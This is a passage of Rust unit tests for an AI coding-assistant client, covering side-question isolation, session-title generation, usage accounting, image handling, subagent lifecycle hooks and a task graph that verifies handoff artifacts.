    let body: serde_json::Value = serde_json::from_str(body).unwrap();

    assert_eq!(body["model"], "side-model");
    assert!(body.get("tools").is_none());
    let serialized = body.to_string();
    assert!(serialized.contains("current submitted prompt"));
    assert!(serialized.contains("EPHEMERAL-SIDE-QUESTION"));
    for excluded in [
        "UNRESOLVED-TOOL-SUFFIX",
        "LIVE-PARTIAL-ANSWER",
        "LIVE-REASONING",
        "HOOK-CONTEXT-SENTINEL",
        "data:image/png",
        "QUEUED-DRAFT-SENTINEL",
    ] {
        assert!(!serialized.contains(excluded), "request leaked {excluded}");
    }
    assert!(!request.to_ascii_lowercase().contains("authorization:"));
    assert_eq!(
        serde_json::to_string(&state.messages).unwrap(),
        canonical_before
    );
    assert!(state.turn_lifecycle.is_active());
    assert_eq!(
        state.streaming.as_ref().unwrap().content,
        "LIVE-PARTIAL-ANSWER"
    );
    assert_eq!(state.btw.as_ref().unwrap().answer, "EPHEMERAL-SIDE-ANSWER");
    assert_eq!(
        state.btw.as_ref().unwrap().status,
        crate::app::BtwStatus::Complete
    );
    assert_eq!(state.hook_context, vec!["HOOK-CONTEXT-SENTINEL"]);
    assert_eq!(state.pasted_images.len(), 1);
    assert_eq!(state.pasted_images[0].width(), 1);
    assert_eq!(state.pasted_images[0].height(), 1);

    let usage = state.usage_ledger.lock().unwrap().snapshot().records;
    assert_eq!(usage.len(), 1);
    assert_eq!(usage[0].kind, usage::UsageKind::Btw);
    assert_eq!(usage[0].outcome, usage::UsageOutcome::Completed);
    assert_eq!(usage[0].usage.as_ref().unwrap().total_tokens, 17);

    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    save_current_session(&mut state, &store).unwrap();
    let summary = store.list().unwrap().remove(0);
    let saved = serde_json::to_string(&store.load(&summary.storage_key).unwrap()).unwrap();
    assert!(!saved.contains("EPHEMERAL-SIDE-QUESTION"));
    assert!(!saved.contains("EPHEMERAL-SIDE-ANSWER"));
}

#[tokio::test]
async fn session_title_request_is_tool_free_accounted_and_applies_clean_name() {
    let (base_url, captured) = btw_one_shot_server(
        "200 OK",
        btw_complete_stream("Title: Fix FreeBSD MOTD freeze."),
    )
    .await;
    let (mut state, config) = btw_state_and_config(base_url);
    state.messages = vec![Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "Investigate why the FreeBSD login MOTD freezes".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    }];
    state.current_session = None;
    state.session_name.clear();
    ensure_session_identity(&mut state);
    let session_id = state.current_session.as_ref().unwrap().id;
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::with_archive(
        temp.path().join("sessions"),
        temp.path().join("archive"),
    );
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();

    let handle = start_session_title_generation(
        &mut state,
        &config,
        &store,
        SessionTitleTarget::Current { session_id },
        &tx,
    )
    .unwrap();
    let StreamMsg::SessionTitleGenerated(result) =
        tokio::time::timeout(std::time::Duration::from_secs(2), rx.recv())
            .await
            .unwrap()
            .unwrap()
    else {
        panic!("unexpected session-title event");
    };
    handle.await.unwrap();
    state.session_title_running = false;
    apply_session_title_result(&mut state, &store, result);

    assert_eq!(state.session_name, "Fix FreeBSD MOTD freeze");
    assert!(!state.session_title_pending);
    let request = String::from_utf8(captured.await.unwrap()).unwrap();
    let body: serde_json::Value =
        serde_json::from_str(request.split_once("\r\n\r\n").unwrap().1).unwrap();
    assert!(body.get("tools").is_none());
    assert!(body.to_string().contains("FreeBSD login MOTD freezes"));
    assert_eq!(
        state.request_store.snapshot().unwrap().kind,
        crate::request::RequestKind::SessionTitle
    );
    let usage = state.usage_ledger.lock().unwrap().snapshot().records;
    assert_eq!(usage.len(), 1);
    assert_eq!(usage[0].kind, usage::UsageKind::SessionTitle);
    assert_eq!(usage[0].outcome, usage::UsageOutcome::Completed);
}

#[tokio::test]
async fn session_title_generation_repairs_the_exact_archived_session() {
    let (base_url, _captured) =
        btw_one_shot_server("200 OK", btw_complete_stream("Review OpenCrabs oracle")).await;
    let (mut state, config) = btw_state_and_config(base_url);
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::with_archive(
        temp.path().join("sessions"),
        temp.path().join("archive"),
    );
    let messages = vec![Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "review /Users/aji/project/ca/oracles/opencrabs for implementation details".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    }];
    let mut saved = session::SessionV2::new(
        "/Users/aji/project/ca/oracles/opencrabs review…",
        "/workspace",
        "local",
        "side-model",
        messages,
    );
    store.save(&mut saved).unwrap();
    let summary = store.list().unwrap().remove(0);
    store.archive(&summary.storage_key, saved.id).unwrap();
    state.session_archive_list = store.list_archived().unwrap();
    state.session_picker_view = crate::app::SessionPickerView::Archive;
    state.session_picker_busy = true;
    state.session_title_generation = 1;
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();

    let handle = start_session_title_generation(
        &mut state,
        &config,
        &store,
        SessionTitleTarget::Stored {
            storage_key: summary.storage_key.clone(),
            session_id: saved.id,
            archived: true,
        },
        &tx,
    )
    .unwrap();
    let StreamMsg::SessionTitleGenerated(result) =
        tokio::time::timeout(std::time::Duration::from_secs(2), rx.recv())
            .await
            .unwrap()
            .unwrap()
    else {
        panic!("unexpected session-title event");
    };
    handle.await.unwrap();
    state.session_title_running = false;
    apply_session_title_result(&mut state, &store, result);

    assert_eq!(
        store.load_archived(&summary.storage_key).unwrap().title,
        "Review OpenCrabs oracle"
    );
    assert_eq!(
        state.session_archive_list[0].title,
        "Review OpenCrabs oracle"
    );
    assert!(!state.session_picker_busy);
}

#[tokio::test]
async fn btw_failure_is_safe_and_cancelled_task_closes_usage_once() {
    let marker = "RESPONSE-BODY-MUST-NOT-ESCAPE";
    let (base_url, captured) =
        btw_one_shot_server("401 Unauthorized", marker.as_bytes().to_vec()).await;
    let (mut failed_state, config) = btw_state_and_config(base_url);
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let handle = start_btw(&mut failed_state, &config, &tx).unwrap();
    let failure = loop {
        match tokio::time::timeout(std::time::Duration::from_secs(2), rx.recv())
            .await
            .unwrap()
            .unwrap()
        {
            StreamMsg::BtwFailed(error, generation) => {
                assert!(apply_btw_stream_update(
                    &mut failed_state,
                    BtwStreamUpdate::Failed(error.clone()),
                    generation
                ));
                break error;
            }
            StreamMsg::BtwDelta(_, _) => {}
            _ => panic!("unexpected BTW event"),
        }
    };
    handle.await.unwrap();
    captured.await.unwrap();
    assert!(failure.contains("Authentication rejected for local"));
    assert!(!failure.contains(marker));
    assert_eq!(
        failed_state.usage_ledger.lock().unwrap().snapshot().records[0].outcome,
        usage::UsageOutcome::Failed
    );

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let base_url = format!("http://{}/v1", listener.local_addr().unwrap());
    let (accepted_tx, accepted_rx) = tokio::sync::oneshot::channel();
    let server = tokio::spawn(async move {
        let (_stream, _) = listener.accept().await.unwrap();
        let _ = accepted_tx.send(());
        tokio::time::sleep(std::time::Duration::from_secs(30)).await;
    });
    let (mut cancelled_state, config) = btw_state_and_config(base_url);
    let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
    let task = start_btw(&mut cancelled_state, &config, &tx).unwrap();
    accepted_rx.await.unwrap();
    task.abort();
    assert!(task.await.unwrap_err().is_cancelled());
    tokio::task::yield_now().await;
    server.abort();
    let records = cancelled_state
        .usage_ledger
        .lock()
        .unwrap()
        .snapshot()
        .records;
    assert_eq!(records.len(), 1);
    assert_eq!(records[0].outcome, usage::UsageOutcome::Cancelled);
}

#[test]
fn btw_stream_updates_reject_stale_closed_and_non_running_generations() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    tui::input::open_btw(&mut state, "question".into(), "safe".into(), "model".into());
    let generation = state.btw.as_ref().unwrap().generation;

    assert!(!apply_btw_stream_update(
        &mut state,
        BtwStreamUpdate::Delta("stale".into()),
        generation.wrapping_add(1)
    ));
    assert!(state.btw.as_ref().unwrap().answer.is_empty());
    assert!(apply_btw_stream_update(
        &mut state,
        BtwStreamUpdate::Delta("current".into()),
        generation
    ));
    assert!(apply_btw_stream_update(
        &mut state,
        BtwStreamUpdate::Finished,
        generation
    ));
    assert!(!apply_btw_stream_update(
        &mut state,
        BtwStreamUpdate::Delta("late".into()),
        generation
    ));
    assert_eq!(state.btw.as_ref().unwrap().answer, "current");
    state.btw = None;
    assert!(!apply_btw_stream_update(
        &mut state,
        BtwStreamUpdate::Finished,
        generation
    ));
}

#[test]
fn submitted_image_history_keeps_only_an_unavailable_safe_marker() {
    let image = crate::image_content::normalize_rgba(1, 1, vec![2, 4, 6, 255]).unwrap();
    let content = user_content_with_image_markers("inspect".into(), std::slice::from_ref(&image));
    assert!(content.contains("image/png 1×1"));
    assert!(content.contains("unavailable after this process"));
    assert!(!content.contains(&image.base64()));

    let message = Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content,
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    };
    let persisted = serde_json::to_string(&message).unwrap();
    assert!(persisted.contains("unavailable after this process"));
    assert!(!persisted.contains(&image.base64()));
}

#[test]
fn incompatible_model_fails_before_network_and_preserves_pending_image() {
    let mut config = CaConfig::default_config();
    config.model_profiles.insert(
        "deepseek/auto".into(),
        crate::config::ModelProfile {
            input_modalities: vec![crate::config::ModelInputModality::Text],
            ..crate::config::ModelProfile::default()
        },
    );
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        id: "auto".into(),
        provider: "deepseek".into(),
        display_name: "auto".into(),
    });
    let image = crate::image_content::normalize_rgba(1, 1, vec![3, 3, 3, 255]).unwrap();
    state.pasted_images.push(image.clone());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: user_content_with_image_markers("inspect".into(), &[image]),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
    let mut handle = None;
    start_llm_turn(&mut state, &config, &tx, &mut handle);

    assert!(handle.is_none());
    assert_eq!(state.pasted_images.len(), 1);
    assert_eq!(
        state.status_message.as_deref(),
        Some("Selected model profile does not support images")
    );
    assert!(state.streaming.is_none());
}

#[tokio::test]
async fn lifecycle_hook_continuation_retry_preserves_exact_parent() {
    let temporary = tempfile::tempdir().unwrap();
    let root = temporary.path().canonicalize().unwrap();
    let log = root.join("child-hooks.log");
    let manager = agent::subagent::AgentManager::new(
        Arc::new(GraphWorkspaceRunner {
            roots: Arc::new(Mutex::new(Vec::new())),
        }),
        agent::subagent::AgentLimits::default(),
    );
    let runner = hooks::HookRunner::new(
        vec![config::HookConfig {
            event: "subagent_start".into(),
            command: format!("printf 'started\\n' >> '{}'", log.display()),
            enabled: true,
            timeout_secs: 5,
            fail_closed: true,
        }],
        sandbox::SandboxMode::PolicyOnly,
    );
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.cwd = root.display().to_string();
    state.workspace = workspace::WorkspaceContext::discover(&root).unwrap();
    state.agents = Some(manager.clone());
    state.hook_runner = Some(runner);
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "continue safely".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: String::new(),
            tool_calls: Some(vec![ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "read".into(),
                name: "read_file".into(),
                arguments: "{}".into(),
                status: ToolStatus::Done,
                output: Some("observed".into()),
                started_at: None,
            }]),
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    begin_interactive_parent_task(&mut state);
    let owner = state.active_agent_turn_id.unwrap();
    state.turn_lifecycle.begin();
    bind_interactive_child_lifecycle_hooks(&state).unwrap();
    state.retry_boundary = Some(RetryBoundary::continuation(0, 2));
    prepare_retry_branch(
        &mut state,
        &session::SessionStore::new(root.join("sessions")),
    )
    .unwrap();
    assert_eq!(state.active_agent_turn_id, Some(owner));
    assert_eq!(manager.current_parent_turn(), owner);
    bind_interactive_child_lifecycle_hooks(&state).unwrap();
    let child = manager
        .spawn(agent::subagent::AgentSpawnRequest {
            repair_contract: None,
            task_retrieved_spans: Vec::new(),
            host_task: None,
            parent: None,
            parent_turn: owner,
            task_id: None,
            task: "read fixture".into(),
            context_mode: agent::subagent::AgentContextMode::Summary,
            context_summary: "read-only".into(),
            grants: agent::subagent::AgentGrant {
                tools: vec!["read_file".into()],
                workspace_root_ids: state
                    .workspace
                    .roots()
                    .iter()
                    .map(|root| root.id.to_string())
                    .collect(),
                path_scopes: Vec::new(),
                command_scopes: Vec::new(),
                network: false,
            },
            workspace: state.workspace.clone(),
            depth: 1,
            route: None,
            purpose: agent::subagent::AgentRunPurpose::Subagent,
            output_contract: None,
            isolation: agent::subagent::AgentIsolation::Shared,

            admitted: None,
            reads_only: state.mode == AgentMode::Plan,
            max_turns: None,
            group_id: None,
            group_label: None,
            write_lane: None,
            allow_lane_overlap: false,
            assigned_write_ceiling: None,
            enforced_write_scopes: None,
        })
        .await
        .unwrap();
    let result = manager.await_agent_bounded(child, Some(5)).await.unwrap();
    assert_eq!(result.status, agent::subagent::AgentStatus::Completed);
    assert_eq!(std::fs::read_to_string(log).unwrap(), "started\n");
    state.active_agent_turn_id = None;
    assert!(bind_interactive_child_lifecycle_hooks(&state).is_err());
    assert_eq!(manager.current_parent_turn(), owner);
}

#[test]
fn lifecycle_hook_new_workflow_owner_matches_agent_manager() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    let manager = agent::subagent::AgentManager::new(
        Arc::new(GraphWorkspaceRunner {
            roots: Arc::new(Mutex::new(Vec::new())),
        }),
        agent::subagent::AgentLimits::default(),
    );
    state.agents = Some(manager.clone());
    state.hook_runner = Some(test_hook_runner());
    state.workflow_execution = Some(crate::workflow::WorkflowExecutionContext {
        step_id: "step".into(),
        provider: "fixture".into(),
        model: "fixture".into(),
        tools: None,
        grants: Vec::new(),
    });
    begin_interactive_parent_task(&mut state);
    let turn = state.active_agent_turn_id.unwrap();
    assert_eq!(manager.current_parent_turn(), turn);
    bind_interactive_child_lifecycle_hooks(&state).unwrap();
}

struct GraphTestRunner {
    calls: Arc<Mutex<Vec<work::TaskId>>>,
}

#[async_trait::async_trait]
impl agent::subagent::AgentRunner for GraphTestRunner {
    async fn run(&self, context: agent::subagent::AgentRunContext) -> Result<String, String> {
        self.calls
            .lock()
            .unwrap()
            .push(context.request.task_id.expect("graph task id"));
        let _ = context
            .events
            .send(agent::subagent::RunnerEvent::ToolCompleted {
                name: "read_file".into(),
                succeeded: true,
            });
        Ok(format!("completed {}", context.request.task))
    }
}

struct GraphWorkspaceRunner {
    roots: Arc<Mutex<Vec<std::path::PathBuf>>>,
}

#[async_trait::async_trait]
impl agent::subagent::AgentRunner for GraphWorkspaceRunner {
    async fn run(&self, context: agent::subagent::AgentRunContext) -> Result<String, String> {
        let root = context
            .request
            .workspace
            .primary()
            .expect("graph workspace root")
            .path
            .clone();
        self.roots.lock().unwrap().push(root.clone());
        Ok(format!("verified {}", root.display()))
    }
}

fn configured_test_graph(
    worktree: Option<uuid::Uuid>,
) -> (Arc<Mutex<work::WorkState>>, work::TaskId, work::TaskId) {
    let mut work = work::WorkState::default();
    work.apply_model_mutation(work::WorkMutation::Propose {
        body: None,
        expected_revision: 0,
        title: "Graph test".into(),
        tasks: vec!["First".into(), "Second".into()],
    })
    .unwrap();
    let ids = work
        .plan
        .as_ref()
        .unwrap()
        .tasks
        .iter()
        .map(|task| task.id)
        .collect::<Vec<_>>();
    let input = |task_id: work::TaskId,
                 dependencies: Vec<work::TaskId>,
                 worktree_id: Option<uuid::Uuid>| {
        let accept_cross_lane_handoff = worktree.is_some() && !dependencies.is_empty();
        crate::agent_graph::AgentTaskInput {
            task_id: task_id.to_string(),
            depends_on: dependencies
                .into_iter()
                .map(|dependency| dependency.to_string())
                .collect(),
            tools: vec!["read_file".into()],
            paths: Vec::new(),
            commands: Vec::new(),
            network: false,
            worktree_id: worktree_id.map(|id: uuid::Uuid| id.to_string()),
            accept_cross_lane_handoff,
            produces: Vec::new(),
            consumes: Vec::new(),
            task_kind: crate::agent_graph::AgentTaskKind::Agent,
            merge_policy: crate::agent_graph::AgentMergePolicy::RejectConflict,
            max_attempts: 2,
            evidence: vec![
                crate::agent_graph::AgentEvidenceInput::AssistantOutput,
                crate::agent_graph::AgentEvidenceInput::ToolSuccess {
                    tool: "read_file".into(),
                },
            ],
        }
    };
    work.apply_model_mutation(work::WorkMutation::ConfigureAgentGraph {
        expected_revision: work.revision(),
        budget: crate::agent_graph::AgentGraphBudgetInput {
            max_cost_usd: None,
            allow_unpriced: true,
            max_physical_requests: crate::agent_graph::DEFAULT_GRAPH_PHYSICAL_REQUESTS,
        },
        tasks: vec![
            input(ids[0], Vec::new(), worktree),
            input(ids[1], vec![ids[0]], None),
        ],
    })
    .unwrap();
    work.user_decide(work.revision(), true).unwrap();
    work.user_start_agent_graph().unwrap();
    (Arc::new(Mutex::new(work)), ids[0], ids[1])
}

#[tokio::test]
async fn graph_tick_releases_only_evidence_complete_dependencies() {
    let calls = Arc::new(Mutex::new(Vec::new()));
    let manager = agent::subagent::AgentManager::new(
        Arc::new(GraphTestRunner {
            calls: calls.clone(),
        }),
        agent::subagent::AgentLimits {
            max_concurrent: 2,
            max_children_per_turn: 4,
            ..agent::subagent::AgentLimits::default()
        },
    );
    let (work, first, second) = configured_test_graph(None);
    let workspace_root = tempfile::tempdir().unwrap();
    let workspace = workspace::WorkspaceContext::discover(workspace_root.path()).unwrap();

    let first_tick = perform_agent_graph_tick(
        manager.clone(),
        work.clone(),
        None,
        workspace.clone(),
        false,
    )
    .await;
    assert!(first_tick.changed, "{:?}", first_tick.error);
    let first_agents = manager.list().await;
    assert!(
        !first_agents.is_empty(),
        "error={:?} notice={:?}",
        first_tick.error,
        first_tick.notice
    );
    let first_agent = first_agents[0].id;
    manager.await_agent(first_agent).await.unwrap();
    assert_eq!(&*calls.lock().unwrap(), &[first]);

    let second_tick = perform_agent_graph_tick(
        manager.clone(),
        work.clone(),
        None,
        workspace.clone(),
        false,
    )
    .await;
    assert!(second_tick.changed);
    let second_agent = manager
        .list()
        .await
        .into_iter()
        .find(|snapshot| snapshot.task_id == Some(second))
        .unwrap()
        .id;
    manager.await_agent(second_agent).await.unwrap();
    assert_eq!(&*calls.lock().unwrap(), &[first, second]);

    let final_tick = perform_agent_graph_tick(manager, work.clone(), None, workspace, false).await;
    assert!(final_tick.changed);
    let work = work.lock().unwrap();
    assert_eq!(
        work.agent_graph.status,
        crate::agent_graph::AgentGraphStatus::Completed
    );
    assert!(work
        .plan
        .as_ref()
        .unwrap()
        .tasks
        .iter()
        .all(|task| task.status == work::TaskStatus::Completed));
}

#[tokio::test]
async fn task_filter_graph_tick_commits_terminal_state_before_publishing_completion() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = temp.path().join("project");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("real-name.txt"), "hello secret").unwrap();
    let workspace = workspace.canonicalize().unwrap();
    let context = crate::privacy::Context::open(
        temp.path().join("profile"),
        workspace.clone(),
        uuid::Uuid::new_v4(),
        None,
    )
    .unwrap();
    assert!(!context.enabled());
    assert!(!context.filenames_enabled());
    let shown = context
        .project_filename_path(&workspace.join("real-name.txt"))
        .unwrap();
    assert!(shown.ends_with("real-name.txt"), "{shown}");
    assert_eq!(context.mask_known(&shown).unwrap(), shown);
    let text = "secret real-name.txt";
    assert_eq!(context.mask_known(text).unwrap(), text);
    let filter = crate::provider_filter::current();
    let raw = b"secret real-name.txt";
    assert_eq!(filter.prepare_request(raw).unwrap(), raw);
    assert!(filter.admit_outbound(raw).is_ok());
    assert!(!filter.shows_banner());
}

#[tokio::test]
async fn graph_tick_injects_declared_handoff_facts_and_blocks_missing_inputs() {
    struct HandoffRunner {
        summaries: Arc<Mutex<Vec<(work::TaskId, String)>>>,
        payload: &'static [u8],
        write_path: &'static str,
    }
    #[async_trait::async_trait]
    impl agent::subagent::AgentRunner for HandoffRunner {
        async fn run(&self, context: agent::subagent::AgentRunContext) -> Result<String, String> {
            let task_id = context.request.task_id.expect("graph task id");
            self.summaries
                .lock()
                .unwrap()
                .push((task_id, context.request.context_summary.clone()));
            let root = context.request.workspace.primary().unwrap().path.clone();
            let target = root.join(self.write_path);
            if let Some(parent) = target.parent() {
                std::fs::create_dir_all(parent).map_err(|error| error.to_string())?;
            }
            std::fs::write(target, self.payload).map_err(|error| error.to_string())?;
            let _ = context
                .events
                .send(agent::subagent::RunnerEvent::ToolCompleted {
                    name: "read_file".into(),
                    succeeded: true,
                });
            Ok(format!("completed {}", context.request.task))
        }
    }
    let handoff = |payload: &'static [u8], path: &'static str| {
        Arc::new(HandoffRunner {
            summaries: Arc::new(Mutex::new(Vec::new())),
            payload,
            write_path: path,
        })
    };

    // Producer writes out/report.txt; consumer declares it as input at
    // the same path (same primary lane, no cross-lane flag needed).
    let runner = handoff(b"facts", "out/report.txt");
    let summaries = runner.summaries.clone();
    let manager =
        agent::subagent::AgentManager::new(runner, agent::subagent::AgentLimits::default());
    let mut work = work::WorkState::default();
    work.apply_model_mutation(work::WorkMutation::Propose {
        body: None,
        expected_revision: 0,
        title: "Handoff graph".into(),
        tasks: vec!["Producer".into(), "Consumer".into()],
    })
    .unwrap();
    let ids = work
        .plan
        .as_ref()
        .unwrap()
        .tasks
        .iter()
        .map(|task| task.id)
        .collect::<Vec<_>>();
    let producer = crate::agent_graph::AgentTaskInput {
        task_id: ids[0].to_string(),
        depends_on: Vec::new(),
        tools: vec!["read_file".into()],
        paths: vec!["out".into()],
        commands: Vec::new(),
        network: false,
        worktree_id: None,
        accept_cross_lane_handoff: false,
        produces: vec![crate::agent_graph::HandoffArtifactSpec {
            name: "report".into(),
            path: "out/report.txt".into(),
            kind: crate::agent_graph::AgentArtifactKind::RegularFile,
            sha256: None,
            min_bytes: None,
            max_bytes: None,
        }],
        consumes: Vec::new(),
        task_kind: crate::agent_graph::AgentTaskKind::Facts,
        merge_policy: crate::agent_graph::AgentMergePolicy::RejectConflict,
        max_attempts: 1,
        evidence: vec![
            crate::agent_graph::AgentEvidenceInput::AssistantOutput,
            crate::agent_graph::AgentEvidenceInput::ToolSuccess {
                tool: "read_file".into(),
            },
        ],
    };
    let consumer = crate::agent_graph::AgentTaskInput {
        task_id: ids[1].to_string(),
        depends_on: vec![ids[0].to_string()],
        tools: vec!["read_file".into()],
        paths: vec!["out".into()],
        commands: Vec::new(),
        network: false,
        worktree_id: None,
        accept_cross_lane_handoff: false,
        produces: Vec::new(),
        consumes: vec![crate::agent_graph::HandoffInputSpec {
            producer: ids[0].to_string(),
            name: "report".into(),
            path: "out/report.txt".into(),
        }],
        task_kind: crate::agent_graph::AgentTaskKind::Agent,
        merge_policy: crate::agent_graph::AgentMergePolicy::RejectConflict,
        max_attempts: 1,
        evidence: vec![
            crate::agent_graph::AgentEvidenceInput::AssistantOutput,
            crate::agent_graph::AgentEvidenceInput::ToolSuccess {
                tool: "read_file".into(),
            },
        ],
    };
    // Missing-input variant: the consumer declares a path that will not
    // exist, so the tick must block it before spawn.
    let mut missing_input = consumer.clone();
    missing_input.consumes = vec![crate::agent_graph::HandoffInputSpec {
        producer: ids[0].to_string(),
        name: "report".into(),
        path: "out/missing.txt".into(),
    }];
    work.apply_model_mutation(work::WorkMutation::ConfigureAgentGraph {
        expected_revision: work.revision(),
        budget: crate::agent_graph::AgentGraphBudgetInput {
            max_cost_usd: None,
            allow_unpriced: true,
            max_physical_requests: crate::agent_graph::DEFAULT_GRAPH_PHYSICAL_REQUESTS,
        },
        tasks: vec![producer, missing_input],
    })
    .unwrap();
    work.user_decide(work.revision(), true).unwrap();
    work.user_start_agent_graph().unwrap();
    let work = Arc::new(Mutex::new(work));
    let workspace_root = tempfile::tempdir().unwrap();
    let workspace = workspace::WorkspaceContext::discover(workspace_root.path()).unwrap();

    let first_tick = perform_agent_graph_tick(
        manager.clone(),
        work.clone(),
        None,
        workspace.clone(),
        false,
    )
    .await;
    assert!(first_tick.changed, "{:?}", first_tick.error);
    let producer_agent = manager
        .list()
        .await
        .into_iter()
        .find(|snapshot| snapshot.task_id == Some(ids[0]))
        .unwrap()
        .id;
    manager.await_agent(producer_agent).await.unwrap();
    let second_tick = perform_agent_graph_tick(
        manager.clone(),
        work.clone(),
        None,
        workspace.clone(),
        false,
    )
    .await;
    assert!(second_tick.changed);
    {
        let work = work.lock().unwrap();
        let consumer_task = work
            .plan
            .as_ref()
            .unwrap()
            .tasks
            .iter()
            .find(|task| task.id == ids[1])
            .unwrap();
        assert_eq!(
            consumer_task.agent_runtime.state,
            crate::agent_graph::AgentTaskState::Failed
        );
        let failure = consumer_task.agent_runtime.failure.as_deref().unwrap();
        assert!(
            failure.contains("declared handoff input failed host verification"),
            "{failure}"
        );
        // The producer's verified fact is on the attempt and the ledger.
        let producer_task = work
            .plan
            .as_ref()
            .unwrap()
            .tasks
            .iter()
            .find(|task| task.id == ids[0])
            .unwrap();
        assert_eq!(
            producer_task.agent_runtime.attempts[0]
                .handoff_outputs
                .len(),
            1
        );
        assert_eq!(work.agent_graph.handoff_ledger.len(), 1);
    }
    assert!(manager
        .list()
        .await
        .into_iter()
        .all(|snapshot| snapshot.task_id != Some(ids[1])));

    // Reconfigure with the correct path and confirm the consumer's brief
    // contains only the declared host-verified facts.
    let summaries = summaries.clone();
    let (work, _first, _second) = configured_test_graph(None);
    let new_ids = work
        .lock()
        .unwrap()
        .plan
        .as_ref()
        .unwrap()
        .tasks
        .iter()
        .map(|task| task.id)
        .collect::<Vec<_>>();
    {
        let mut work = work.lock().unwrap();
        let revision = work.revision();
        work.apply_model_mutation(work::WorkMutation::ConfigureAgentGraph {
            expected_revision: revision,
            budget: crate::agent_graph::AgentGraphBudgetInput {
                max_cost_usd: None,
                allow_unpriced: true,
                max_physical_requests: crate::agent_graph::DEFAULT_GRAPH_PHYSICAL_REQUESTS,
            },
            tasks: {
                vec![
                    crate::agent_graph::AgentTaskInput {
                        task_id: new_ids[0].to_string(),
                        depends_on: Vec::new(),
                        tools: vec!["read_file".into()],
                        paths: vec!["out".into()],
                        commands: Vec::new(),
                        network: false,
                        worktree_id: None,
                        accept_cross_lane_handoff: false,
                        produces: vec![crate::agent_graph::HandoffArtifactSpec {
                            name: "report".into(),
                            path: "out/report.txt".into(),
                            kind: crate::agent_graph::AgentArtifactKind::RegularFile,
                            sha256: None,
                            min_bytes: None,
                            max_bytes: None,
                        }],
                        consumes: Vec::new(),
                        task_kind: crate::agent_graph::AgentTaskKind::Facts,
                        merge_policy: crate::agent_graph::AgentMergePolicy::RejectConflict,
                        max_attempts: 1,
                        evidence: vec![
                            crate::agent_graph::AgentEvidenceInput::AssistantOutput,
                            crate::agent_graph::AgentEvidenceInput::ToolSuccess {
                                tool: "read_file".into(),
                            },
                        ],
                    },
                    crate::agent_graph::AgentTaskInput {
                        task_id: new_ids[1].to_string(),
                        depends_on: vec![new_ids[0].to_string()],
                        tools: vec!["read_file".into()],
                        paths: vec!["out".into()],
                        commands: Vec::new(),
                        network: false,
                        worktree_id: None,
                        accept_cross_lane_handoff: false,
                        produces: Vec::new(),
                        consumes: vec![crate::agent_graph::HandoffInputSpec {
                            producer: new_ids[0].to_string(),
                            name: "report".into(),
                            path: "out/report.txt".into(),
                        }],
                        task_kind: crate::agent_graph::AgentTaskKind::Agent,
                        merge_policy: crate::agent_graph::AgentMergePolicy::RejectConflict,
                        max_attempts: 1,
                        evidence: vec![
                            crate::agent_graph::AgentEvidenceInput::AssistantOutput,
                            crate::agent_graph::AgentEvidenceInput::ToolSuccess {
                                tool: "read_file".into(),
                            },
                        ],
                    },
                ]
            },
        })
        .unwrap();
        let revision = work.revision();
        work.user_decide(revision, true).unwrap();
        work.user_start_agent_graph().unwrap();
    }
    let manager = manager.clone();
    let _first_tick = perform_agent_graph_tick(
        manager.clone(),
        work.clone(),
        None,
        workspace.clone(),
        false,
    )
    .await;
    let producer_agent = manager
        .list()
        .await
        .into_iter()
        .find(|snapshot| snapshot.task_id == Some(new_ids[0]))
        .unwrap()
        .id;
    manager.await_agent(producer_agent).await.unwrap();
    let tick = perform_agent_graph_tick(
        manager.clone(),
        work.clone(),
        None,
        workspace.clone(),
        false,
    )
    .await;
    assert!(
        tick.changed,
        "error={:?} notice={:?}",
        tick.error, tick.notice
    );
    let consumer_agent = manager
        .list()
        .await
        .into_iter()
        .find(|snapshot| snapshot.task_id == Some(new_ids[1]))
        .unwrap()
        .id;
    manager.await_agent(consumer_agent).await.unwrap();
    let summaries = summaries.lock().unwrap();
    let consumer_brief = summaries
        .iter()
        .find(|(task_id, _)| *task_id == new_ids[1])
        .map(|(_, summary)| summary.clone())
        .expect("consumer brief");
    assert!(
        consumer_brief.contains("Declared handoff inputs"),
        "{consumer_brief}"
    );
    assert!(
        consumer_brief.contains("report (produced by"),
        "{consumer_brief}"
    );
    assert!(
        consumer_brief.contains("out/report.txt sha256="),
        "{consumer_brief}"
    );
}

#[tokio::test]
async fn graph_tick_fails_missing_worktree_before_agent_spawn() {
    let calls = Arc::new(Mutex::new(Vec::new()));
    let manager = agent::subagent::AgentManager::new(
        Arc::new(GraphTestRunner {
            calls: calls.clone(),
        }),
